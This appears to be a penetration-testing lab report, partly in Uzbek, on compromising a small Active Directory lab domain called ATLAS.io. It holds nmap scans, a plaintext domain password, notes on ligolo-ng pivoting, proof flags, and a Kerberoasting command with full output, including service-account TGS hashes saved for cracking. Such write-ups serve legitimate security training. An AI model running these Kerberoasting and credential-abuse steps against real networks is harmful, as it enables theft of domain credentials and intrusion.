# Active Directory (Jalolov Javohir)

| Target IP-Address: | 10.15.1.215; 172.90.0.120; 172.90.0.100 |
| --- | --- |
| Operation System: | Windows, Windows Server |
| Open ports: | 80,135,139,389,445,464,593,636,3268,3269,3389,5985 |

# Report:

# MS01

MS01 credentials:

| Username: | Password |
| --- | --- |
| e.johnson | Welcome2024 |

nmap scan:

```bash
sudo nmap -sVC 10.15.1.215

PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2025-12-14T14:45:51+00:00; 0s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: ATLAS
|   NetBIOS_Domain_Name: ATLAS
|   NetBIOS_Computer_Name: MS01
|   DNS_Domain_Name: ATLAS.io
|   DNS_Computer_Name: MS01.ATLAS.io
|   DNS_Tree_Name: ATLAS.io
|   Product_Version: 10.0.19041
|_  System_Time: 2025-12-14T14:45:47+00:00
| ssl-cert: Subject: commonName=MS01.ATLAS.io
| Not valid before: 2025-12-11T20:54:07
|_Not valid after:  2026-06-12T20:54:07
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: MS01, NetBIOS user: <unknown>, NetBIOS MAC: bc:24:11:09:26:dd (Proxmox Server Solutions GmbH)
| smb2-time: 
|   date: 2025-12-14T14:45:47
|_  start_date: N/A
```

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%201.png)

 MS02 va DC01 machine larni enemurate qilish uchun  ligolo -ng orqali pivoting qilamiz:

Kali mashinada ligolo-proxy ishga tushirish:

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%202.png)

MS01 Windows machineda  ligolo-agent.exe ishlatish:

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%203.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%204.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%205.png)

MS01 da Administrator huquqi DC01 dan keyin olindi:

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%206.png)

```bash
*Evil-WinRM* PS C:\Users\Administrator.ATLAS\desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

```

MS01 Admin Flag:

```bash
type proof.txt
6394684c4d12342dc5ad18cdcc687b14
```

# MS02

nmap scanning:

```bash
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DESKTOP-3LAGIO6.ATLAS.io
| Not valid before: 2025-12-10T21:04:43
|_Not valid after:  2026-06-11T21:04:43
|_ssl-date: 2025-12-14T13:13:06+00:00; +2s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: ATLAS
|   NetBIOS_Domain_Name: ATLAS
|   NetBIOS_Computer_Name: DESKTOP-3LAGIO6
|   DNS_Domain_Name: ATLAS.io
|   DNS_Computer_Name: DESKTOP-3LAGIO6.ATLAS.io
|   DNS_Tree_Name: ATLAS.io
|   Product_Version: 10.0.19041
|_  System_Time: 2025-12-14T13:13:03+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: DESKTOP-3LAGIO6, NetBIOS user: <unknown>, NetBIOS MAC: bc:24:11:20:f4:b3 (Proxmox Server Solutions GmbH)
| smb2-time: 
|   date: 2025-12-14T13:13:02
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
```

MS02 machine ga kirish DC01 dan keyin olindi

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%207.png)

```bash
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

```

MS02 ( DESKTOP-3LAGIO6 ) machinega Adminstrator huquqi bilan olindi.

Admin flag:

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%208.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%209.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2010.png)

MS02 Admin Flag:

```bash
type proof.txt
20aacbd79d446bb9bc69b73ea07440ac
```

# DC01

nmap scan:

```bash
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-12-14 13:11:44Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ATLAS.io0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: ATLAS.io0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.ATLAS.io
| Not valid before: 2025-12-10T20:15:51
|_Not valid after:  2026-06-11T20:15:51
|_ssl-date: 2025-12-14T13:12:05+00:00; +2s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: ATLAS
|   NetBIOS_Domain_Name: ATLAS
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: ATLAS.io
|   DNS_Computer_Name: DC01.ATLAS.io
|   DNS_Tree_Name: ATLAS.io
|   Product_Version: 10.0.20348
|_  System_Time: 2025-12-14T13:11:58+00:00
5357/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 1s, deviation: 0s, median: 1s
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: bc:24:11:1e:62:75 (Proxmox Server Solutions GmbH)
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2025-12-14T13:11:57
|_  start_date: N/A

```

Domen Controllerda svc userlarni va hashini olish:

```bash
impacket-GetUserSPNs ATLAS.io/e.johnson:Welcome2024 -dc-ip 172.90.0.100 -request
Impacket v0.14.0.dev0+20251117.163331.7bd0d5ab - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName              Name        MemberOf                                       PasswordLastSet             LastLogon                   Delegation 
--------------------------------  ----------  ---------------------------------------------  --------------------------  --------------------------  ----------
MSSQLSvc/sqlserver.ATLAS.io:1433  svc_sqldb   CN=Audit_Readers,OU=Lab_Groups,DC=ATLAS,DC=io  2025-12-12 17:17:24.066606  2025-12-14 04:54:26.399088             
HTTP/webapp.ATLAS.io              svc_webapp                                                 2025-12-12 17:17:24.355099  2025-12-14 01:50:22.457312             
BACKUPEXEC/backup.ATLAS.io        svc_backup                                                 2025-12-12 17:17:24.566913  <never>                                
SMTP/mail.ATLAS.io                svc_mail                                                   2025-12-12 17:17:24.797405  2025-12-14 01:50:23.457517             

[-] CCache file is not found. Skipping...
$krb5tgs$23$*svc_sqldb$ATLAS.IO$ATLAS.io/svc_sqldb*$c74c90b3d64cd8488293de233d09004e$9d7d70500e28d421241d626e9d2d1323a02903b440553105cc2fb4acdec055b928b47183daf633213eed8a72b1b099cfabd2cf113644c81a960858f0bd8aa7e73a78eb43463f0623f69cfab9e7a0032117097d9a494a6a5fc7d09412ccbb3e5ae37b83fa867d3dab2d4cffb588fd05302846ac7cc34d8930658a388eba1ceeba550ce93f1acf32c9ad1692018107e62cec08bb21505c6929b83264fa4102eb92c65e16dddbf48b2537552a3ca45d3155dbdbcf105883047e0074258c6d29bf0372bd80ed77e4530d403dfcb245e78c929cc046f62dfdd508aedb06611864bba95c50b94aebbc19ff9a2a304eb2f931899bcbd8ddbea610e8bb034965919b97440a7977ec43c08813d692a26765734293a6c3f1288140605c53476623c7db5b61c691cc7a3630e9dbec3e8f5dc338685a2fe92d8cc92f420c507c4bedfc79f31e4963ef395fc839b874fd37654c49229ffb8ad16013c1d6447bf6bbb13c88902d75bf0bc2a71efd742ce06acac442e6f2ada9685bc6d8fb4e77ce61000e8c50e9b1e043140bec8713ec071650170fe47f3bb594f77ff2277bb6fdc2c58aea4d5c182af665d83e7ab6d4182381f982302796a04457eecbc5332d86f32af3a0e009b6582540cf3f3b8a3e3c1ad103e583f9711278be78b09ca22c2bd738b12becf6a8b1969847fe04e3c8ade1b049de51a1df8334b68342d897ff7aa2d34256c57d1b7beb3d4c31f6a4a792868818bd5d0f3d507c81806d13d00b1e438250035d53d7619dd246ab999b1a0440e1fcba15d896042cd714e176fd686cdda2e8bfc562466579513fdbb4903f1f9c98da1c3032e899e8aeb47031a8f1806f307e4148c2472f5c34f42e088926f5bdedd5eacbd0209adfccc0390f24aa1c708bc43e9ddd807f49400338298fea0a8aa8c3e5a9151cf976a467f1afc6394e8eb108f6cb381edc292531f6852604196eac456e002cd879afdc8d4f8c06f665ee0e3cee9436a7287cb1748146c3cff55bad81d8533180aa7a98f9903589774ffe7b7be3cd0c557b485ded9666d4d928552b3330c9c85247e904c22ebf00e05fa3be21b776c700ed565282125dc1b91757c7df7f9b746d2720faed899a4dcd1b97f1132678678e1103674805c456e04ae7103dd1f1b1ea6294c7637ab1742875a924b3d1162cbe5eef116bddb395dc794a75e767162861a3abe700dca3b8575e244ef693616305d258e77493efb9c7b8b90ebe0d0fb803cb4f4656a75913a28955c0ca1302a651c866dbf72de374ceb36df70ba5e1486cf60129a09716f8881fba0232bf688b0e152a887c57ca5b797f9f2cb69758bf915f6a31020336e76cde67a4cc6f49146bafb82579b1c97f86ae131c78d0277899a75029c0032740ea9145befd83dfd56da9017b5089d67eea79acb25ca34f94e0fc
$krb5tgs$23$*svc_webapp$ATLAS.IO$ATLAS.io/svc_webapp*$48e5cde2147c9eb913e4189a2914adf6$96a8ca3d3c9b0eceaed540d02c2d8d04225663d6452a61b99bb71502ed1c4356f1467e895a5dd69cdc69f69d5a958a280826a37be91521084cf2d496f809398553c62c1546643bfc7b257634ec5bc7187c3355f748fb55fde593ed1b9531f23040aee11fe4689c4adc8db9145a42310a10bff261d5ba92aa3fa411b86369b18dcdcebd250654a50d0fc687a6db105492367624f17393df1c709c28e00dcae30a8df9a7237e0f3ceb57c589eeb588215f77b440f64836ddd6c1c56284b4d1d484953776d36646711df0f8091e76625f469209186066f24411bff70c4c2837c4b0e5006d2643e8738994a1a215e766b67b09febf1bd6e71755b312628fc574baa7e82c7aef199948e7c04fb86d43836b940a0673232300733b5637d19e77912cb931f66d5dd8ef1cb42911beff198621fe6df94c6106185aae77da76012223f0c6c64be0dd7d5aa0ce459fdca030bf71e81657a78a5bb9b8a9163372da3fac5ac938817eb9f41a96e6db1d54eee92c04a2dea289f5392a28c09a3c901e00e8133cee6b9492293b2299b6af7d139928f35c1c42b1183701ff002761dfb44e3c53d5f44bfb1fa6f7a726c41d78d3deea3e4a153a35ee8f87b607c0bec3f8639f27a5b9cdb3999caba7d4308ade6c60f6c001ef499eaf63b4599778096c6eac7af63833f63f6f7b9db8ecac6ca2495c55987d30e2203993c57664e01ebba8ecc550ec584b44d4c25715f7ae94742102df363a8ea6a820313608f4226cc30565b576e7038126f1199c3cc91a519c0fc96c75a5064f6e9d6fb0f74d883d05fb6bf6973c6c7d4a695ab0896dadf6c7425cd53124a0e4d4dcd3c89c68c65d402035e199a2edc77854396d0bf99d015edcab8e33fd7b45360f783a16e61706fea274ac0e82eb8864bd70a21d101b37089954301a8bffb6c6d6edcf05afb6f60c8c9b96dce0cd6b8df455f61c76af75ec56d9a2d54aa8d3a0d5715646290a887f404a26f38a675aae1bba02fe43d1f62fedf991e9ca9c876fe56251a4d45ba7b14b31a8361edcfb3cc01514e60e1880a40be297f171586305aa6bf8994911b587c6ef698872aa42ace8ab2671546ec11832a6908f9134fdea6eddaa997961963960dbdeca0e6fdb8e45fa5bc03ccb8a21ee047106e6461dd50606ad404faeeb0bf1d804f357f34bae1f4799aec987f2c7f920271f320f975a3a9a5c996ff2da8c602cf91ccdf60a5c049dd4aeeb5866d0d55f5d3693de04911c600e596c9973242fcd7f9dec296b943eca609b30380c8854f4c66f3e9001169d11a52e83da04f5d1d71d356182a1641d4d876d185f1cb4a67397cf6cfb4b440d8372f95e5c2a4e643ca4ffebbd2234b88667c269bbcc87868f00208cde5055f57c718226f77d53c65de2b15d6f4dd569c76189f1e9467e6dc40130196d39
$krb5tgs$23$*svc_backup$ATLAS.IO$ATLAS.io/svc_backup*$9bf46a7bb42aadf2c8888e5ccd31a260$58161163856fe489dedc83cd0ede1a0d1ad5bf14db20e87137727f50ec83fd4c34db52d5753657b4600f31f210788173487fc738b12196662e7058d1672dadf749934b95db1d100226027ac26be96c67e26ed9ef4cc1224b55752e65c227f1fbbf14d416388fb8ee39a4d46f5df5a174c9582c3c6bad71887388d3d66e1d45e6e3773b1504952859243a1839bdd3a326359f6dc2f12854defa644d418c00935aae1ad6986611084bc22d73486da0efc6c8e0fc23616dc892f6e4a6d3dd39c56e36fe6f018137c2f4d7a341d36093d73c33d74939fabb67daa16eb36a889f046836022032f149a4be567286d2727164060bf7ccb4b9df0bbe9824ad8120d0098e9528290cb879a37584d89fb7af0355f8a706af42a49ca37d433477ac6bf5d374bb6e22bef1191cfd189cac06a35b560b345f1add29cdc08d7f6faf49dd5d1599ac2aa25ed528bb3f9655c88de056e4596c5741e8d09a27ca3867f915394ea1e1ae71f9c4a63a1d69c4defa3f5a8f67a8e1fb9f2f7bae34e40962915779b2a25518b3221dde2c42e81dc43c0bb66513ad3282adadc7df49696ff68d9ea0cbdff097f8efc7299a5f971f657be0afd8c61df766e362a9d7cc8d836af84e73e1bd7659d13e51416614facb7235e354c5890877e17e2634376a6b981cfb021eb5cd662624b2c40c2298e761015039b897aab59b285121438d0bbbe158598f4286d7e1009087c9a376dfd968c10c4addfbde8297fb3f115834fe69f9f643f47788c01298e06886f62b08c237b02014d1a105049a2a177dddd4266a3b7408326203852150f5bb2c21df961a2f17067d25104b6fb6ddfcdf4403426973976ec8777c9351dfc3d042e79cf8f961dfb6a61bf68f7d5a485e8aeec7cce0d74948ccee508cd7456eed0e55af7e3dcf0824f090c25b0e5dee14c6635b459204900cea5344af31e115905c99e9cf9c7c8e19d613fed66513e762af1a9af5224670cd111ae90f064424202e6a19cddb0f6c0cd7d2ef7dd216c48bb8bbd3fbdb3bfbf71a7738fcae08e4b87d17c472fba3f4b5824c5321c6ba58cdb9a45762daaa97e12bf741b24eeaf99f76909a1df30c9741662605a77fa54dba0e7882f395547310550a565f75b80acdb1df63a1acd0c0d338f8fc9f01c79641223aed0364d79058db2341b99ed3cc6e3442481ea42aa878781ebc68c7de2e55d43b62780703fd5dc699dd554e4525c24cc6b16632c0ef0998e118486e9f083b958a687f029725864497bfc59806af23cba7aa47b6a92615b989b7d20dc0a571fbc4726401b724fe93fa37f380539af495f96fef416925ed924b9774bbeed7e3ea247114d6c4a08c5cffd113cec921c7c7b90a7840ef2f5e5b601a3f712685dd72c53ece0bc19e0799639310cb4dfc2347546906f3b97e50f6bf441d8d285d
$krb5tgs$23$*svc_mail$ATLAS.IO$ATLAS.io/svc_mail*$2b3cbed3180a4b0922f6ca7779bc7994$47b1a6f0dc46a20b0b23358a1e0dc2a0ec5d257e7a521072b437f954eb58f40509cc2d51199d29d3a5f16b0d38fb7a5dd596707fda003c6dc50d43acb713c1f95f796892f7edf412bb37c8daf17e19e06ffea697ef4cfef91e0b195396cf570658dc35ba3c3bdc47835b38bdedf864e7e365bdc2c992d5a0b3757227c8e02464fb622d6797399a9f526edb5b76094af577e9e86eee025d274e8f051e5c86d910f9e3ae2793d87dfcb622ef3f8485864736db58cd01398e83294c5a59f98431cafad2d52544fb4827b033bec7da19a36eec678b62a56d42b24ff3464f789b02f3d6a51dcf8bda2471e109889de1f1ebbcbcbf9a6ca9400ab31fd0e872bfeb03fd3c02f6408a6b781de62c8e3d9031e3a27c6011b58ca465be32ee19a6df2b9baed59afecb8ca9ac63bb0ab3dedeefc91fef9460f4a97d3cf75e60e00715751cb20653c4a0e7a2e0d8752a7676f8ea10509e9588564fe66945a1092be0c2c46eaa596380c4c4a01116993b1f3b83880445a7d681edb1c887f5b874db03996845bf5129a7c8a0e18ce9f2d957915dae94cc0d1f50f7c1c0e9151a0abfaf35bbf174d520ff32bdc512cd9b533c4638850a833926c24b87c726fd6d8168c876197b1302196ae1e8f534dbc27b0922ca6c4f173a018e4a024a0cdab0b9854c217d630a7b398511dfa3c5bea08b7bd6d7c1cf5fa740734b51e8d6a05c08844426549370cc0cbd95b8f8caabdf90a46e6ab000e14064e1fbad15d78a51e1e6169a6a77b6ea1b802fb00209ec299adce31fae515640a632cc19b9ff5fed5cb223b014e4b5102306bbc058e7a3097ac615f0fd4c278aa1407a9cbe321a96a86782c6bcd8c8ef1d8fd5c8c35a0b1a9a74f317b15f631c609688b50d8451f6abbea766f345858c48cd6077cad686ed7e25f50611f4e29689fbc6402b3381341576f6456ab86f22a2baf89b2fb8945b1c0240aaffd7fb5cb9ad477571caac1138a254aeae73dd9f6aa359177ef310d9f7edf7d6f27960d8fa6d96360b48ccb07406626f2ff13080c561c08428abcbd465a1474200236939ba70e946fee799a7e0b24eb862faf03e2becf3c306bf6c00988ab1b07cc42cf14512c8b7554a44fcc086b61a4501b93c4e5f3039a5e0e139f2bab8d8e568a15ba9eee7aa07d99533d1caa59c84982e5799c52b95ea5bad428856bcc5edbd47a864dce46e28f47a27956c8bbe920e4ec4f3f2b4fc0ce2fd29f205a59cdaef60e98bee4585ea94970a6822de6bc6b768340c7e074d0eb9a29e4a4fe8be757ebe5181bd5bfeaa5a7d8b371175397243bfb95a31a33a2779b0dedc750e185992d6a9fabfc32d040d51e367fd433af0f6d0546dd22b1f120c895cae2c9173cfefda8ebe4ddccaaa14938fbec328539f6d1f1de4801f5a102ef4e77703cbde4bcf3b0ee5
```

hashni hashes.txt qilib saqlaymiz:

```bash
$krb5tgs$23$*svc_sqldb$ATLAS.IO$ATLAS.io/svc_sqldb*$7022bd6092762d54156af9d27eaa14d7$0de430d7eb6845118f734c254d7dcac4ed5fe16650b7152e421d7940856760540de57bd7e09d539c8fb5611db42c313685ec86dd76fba672cd546075950708df0f0598b4153aa1d6296b2b7461a41b9e0b4217b5e0ba3cb6ddee866ac5ea2dc25d62ce92d65d6f17773f14c1497e68946abe78208e8b82da749936826a72c612edeb4c1390088c068b085d8d9515e8f1406c1033428fb6acfdfefec7d59e8e7c8a2c9b144128fcb56b588c0ecf7baa4c50b7a3127040b981b3ea492ef1a88f85fb9ae2951e08dbd1a0d8ac783b176c3f84f4385533935d3d2451a4a2168b3da2199417843e2f8e8c9cecb5faf31cab7495f9a39fa6dd397056f1bbe5bd0c9a169384dc88e07441e5fc947485335d514529d7ab8f9e78dabc96f6470b7af5043944b9f2dc383265b19b8204b39fa4a971ac58e4f62cc495360ce263c26e3b79df7d414d6251c4ce0be2671768d8a7acb507a65b7096637245229c9b061b34d22e98a81aea6f00ed3867f81a34379d9c68943a4f4e909c27e48b349ad33e26767ff8a1f2d72993969c2320f76a8cb9699e7331fb4a9997b8e93623677bcf5ce7db7d78a1339a90f121362a0447a882c2fc124ae12e8f64be447a15cfe3975a6c68169ad24cb8ce5492b65b599674340c7df8319a7581429cdfe96fff10be33983acaa2f95845caca472e9d18c0a73a9e10d7751f7e76692336a6b8d93a06f06e3cdde20b809fe657ecd73cadcd7ee262558404fc8a4eafa8d89520baec3e1e209060cb6fec3239477675bd79e92215d3b444b013644d93e778e45bffecca5dd88aa06e70c743368673bddfce17caec259fbd0f4e93edf5880700cb88a966e5fa819053ac22942f40213e8a552d1683224d2d41722824e7f43cea3de9d0585ff8e520060a3894dfd07975728231653a1b32dbdaa3460d7df801a041e14341c3f7ff5b1ff2a6479a23c85b7bbf18be03984d4cb224d579e8ff2dcf7463850a70743edd1a9f2f75248bbded7794d2c6dee362ab6118f1c5861176782ed8f2d6416d500bc72ff127865d1bbb7defa3450ee574dbe98043101f0a9ba43e85cecf447e537bbb6421bee24f9c890ee5b62d00f94470e9260cf9627a6d816144c544dc4065b4fb0aa4ede3a83329f7817a3242a64ec541e7c8a72308f07fd18d55bfe43652f85ecad3e892552eb4caa27b49fdcabc4e1a8155ebdd591881e5be639ed1564772b519aa3c8e1a48a109785d18c918ab5276d8c0fb1c849293218fc7ab6bd1d98fcd43c145b6b7d6c5babab86eda77b829fac46ce2d47bca63d096377ec77fbed4645ba0db803b4a07ab6c4c6ae1a114abb082de84b16b1711cafffa6a75350c7b061b57e0611e558480cf97bb132fef4835d6721c253530f2664679c2353740b3b26a7fd4b353f1500b9383e0fa34838447
$krb5tgs$23$*svc_webapp$ATLAS.IO$ATLAS.io/svc_webapp*$34841983e2dd7fd794cfd1394c9016e6$c9b11c36b68af98b272898c01d8c831aeaf6ce4fc68a0e2b5a50aac68b45eb85051f880a62518a01c6ef0815d2ec2002af8005cb7715c9c1234221a50eca5c29cc1d478f97d0195c9fddfa069514cfc0e1eb292522fbed7d29460e05483ada17a9b9570c7d00427a347a3df0fdbbc417c80815c71e86fea421c99e237178c9a8b8f68b7a83ba99250091ed5a9b054d4aded4553634cde1cac555e185ebf1fd2d933c357b10e469c606ab34412b6ea1370ee3c8023dbf82a52ca95634b6b2dea303eca2aef39ce918278b7eda1dd3e2503a5afab689d9c200b2fc48121b2d18550eb04f1e58116f5cd862f43dcb27d9bcfc6b364d85486bc82f8a4040721684993a4c1f3394f5ea7ef5e88d444c3171c45471d3da790e910f5f48294a00b417ef24f4e9f4977acbe64b44c35eeff0d907e565492b290461c46c6160e67b18b8b6f42dca30a29262643bae94b92f23e8fcaf96dd832fc8b11508ba2af3db1529e4ce3917d7642c1d0b29c725056ec6e06e36b0041fddb613a260ec24619123d3de5285614e42c66997d3a297ece0de8b3a0db314f857b8ba281a347e5ba52c53e0568119875d872f682775867a5dbd00c98297f7b89dca1bda452853e0191f14acf69f1d04627d82957751e14f1e1ce1b6e964fd4f2995842339474ad8470e63d8e98c4cd9c187abcde85be427fc824ab0c8ee82c3eec626b711b6dfe57802255330fc05b7773ad1c19457ad99e3811e54a3ced4845dee049437370bca291bfe9ecf2aa36875aaa6ec72702d9f02117e6e6e9151c2ca66c4ee652d8964a8181bfef11f72a2223c25ee88a13216b59e9648a92cda86e9cb219e5395a0925e2c889d83481dfbc8c5fd099197e28b792a4f6d3b7b1fabedf181d90a4d7f349dca85735253c940b51d7e5df86fd318358d58deba0eb5ba165997b5076d490d1acf75d523ede3c35ad69b607b627da2b9481ac57ab584bb174964bc3d0e1855b832ad9d2e163ce3bd97883ba58f2013e34b5d5fa794cae95c5d2b320694739e23833eb3c40c8f3307e2c10c0cdae5309b77ecdebb8fb650fd28b7ef89740971125a86bf4f9694e6dc473cb0eac9035ef2207a1b3e3373ab5f36a62938e1d7d41c053e6fa8f763a42ab3dbddabda9c8a5c32e8abeced43ac9748f0e5c94494f68f22234dc8d9e407f1c43a528901f8901567c1c46b8f67057f92c867b9b95219b482625cd1a1c1b01e8903d6c6b6dd152fff06ed610439bac473e20018fb73c60f2ed439e5cda13fb2cce336f2b07407d757230feebd7f35047fbb51bb6a7632a7025ea5ba8f28197fb5502de8e8cfed19bb83dafa1b7cb5bd9423fa746fb45ed47fe7b5c729ab9ee4fed9600c5169191bcdaa24f086aed133694beb91b85bed250ced49819de92fa57e45128142f9d2e420d9178022
$krb5tgs$23$*svc_backup$ATLAS.IO$ATLAS.io/svc_backup*$e4a5c2c2113ae09c812674585f746374$18d51cbee3d096be7c8e1802eccc3dcaeb839a16543af79adbd3e4e54fa215d34f691dbab14ba51c76a677f2e9a680deb316806849ef0585be325712db478aa931aa2016fc0f586a89cf75ecfac4b07af52906b1bc60393a6da86f9d8cfd835fbffa83756eb1233433c93114f226ee1df963cf28537edea72f7bece8aa3ecf6d85f45a15f59f7750af88fbc5652082c00c6d377861cc9f9d662d1ff1c9e1a5d72346a41cc8a45cdd8d5f1e0e80b4d50e72db83ddfc8a7cb73badc5c11cc6de0d8d889ad823a397b11619ff2a6ef570d13158454e927a5afed903a827a52425d020dfdb1e1b2f1899f75f4f6ab7b24e4c0dddc11779f85a5cb64706c25b5ac58c0d734ca995b96e4c3325ba463e5d9053cf6f6d07cc12295963af371d74780ef68f4b6dc7637e44b8ede73c9c6c27845ecafdd7659a84dc89b34b95e4987117a5268553715bfeb28b33f608f1cb833884e5fc9ebd280ee1c32ce74bade6ea2d382c12c1f077f7382bb146047267af50b22e1a699c693a48a4870c8ef4d7f3cbe6f64fd78f61c1cb5638e582e8b3829cd369506473ab4b1b487febdacb6abedbeeb726ceaf4a1c72e0e439ba238208c6a105a5f0c2c430fd9597d2a01354f4465df447c701df0401391413700f5023b8a999175f67e1cbe45be32b22702c724faa6467b0e472c329e88b05a466f71f8914bf27da8f49a58106fda7f9b884c64c5e5255076d82363462ff8f37139cc724330600a0db4aace9e352b4bfaf37c9bf4179370853c13512e6e83eb5d7f4cc9ccae8e8ef3e7f40287c2ce1f1f2f6bb35e06c3f9de2544d813bda1b60b7e86d44b793b41b2aa0562210b80e56e787cc543946ac4dd3391b05b29eaf51da800dd269172d8ad05ae57220eb3c82e8ffe32a26a3f656a39a37d3fcc22450da28968c43cdb0aa00adfe4f7f91ce328a7d16b1cb731561b2e7e4180cb555f3d4ab1de2b613e863097dcc54c97041a42fe816a82f28b4657e267323fd4c596afd6edc9758f1fe26ab953f3e5213b89e7d26d93d12bd4f4f9f3711f0561c74bd23eec0b53bf79703851a421877cd352a78b0990fffdbf86cc68f7a3e4b15ca36e53a516c254a1aaf82398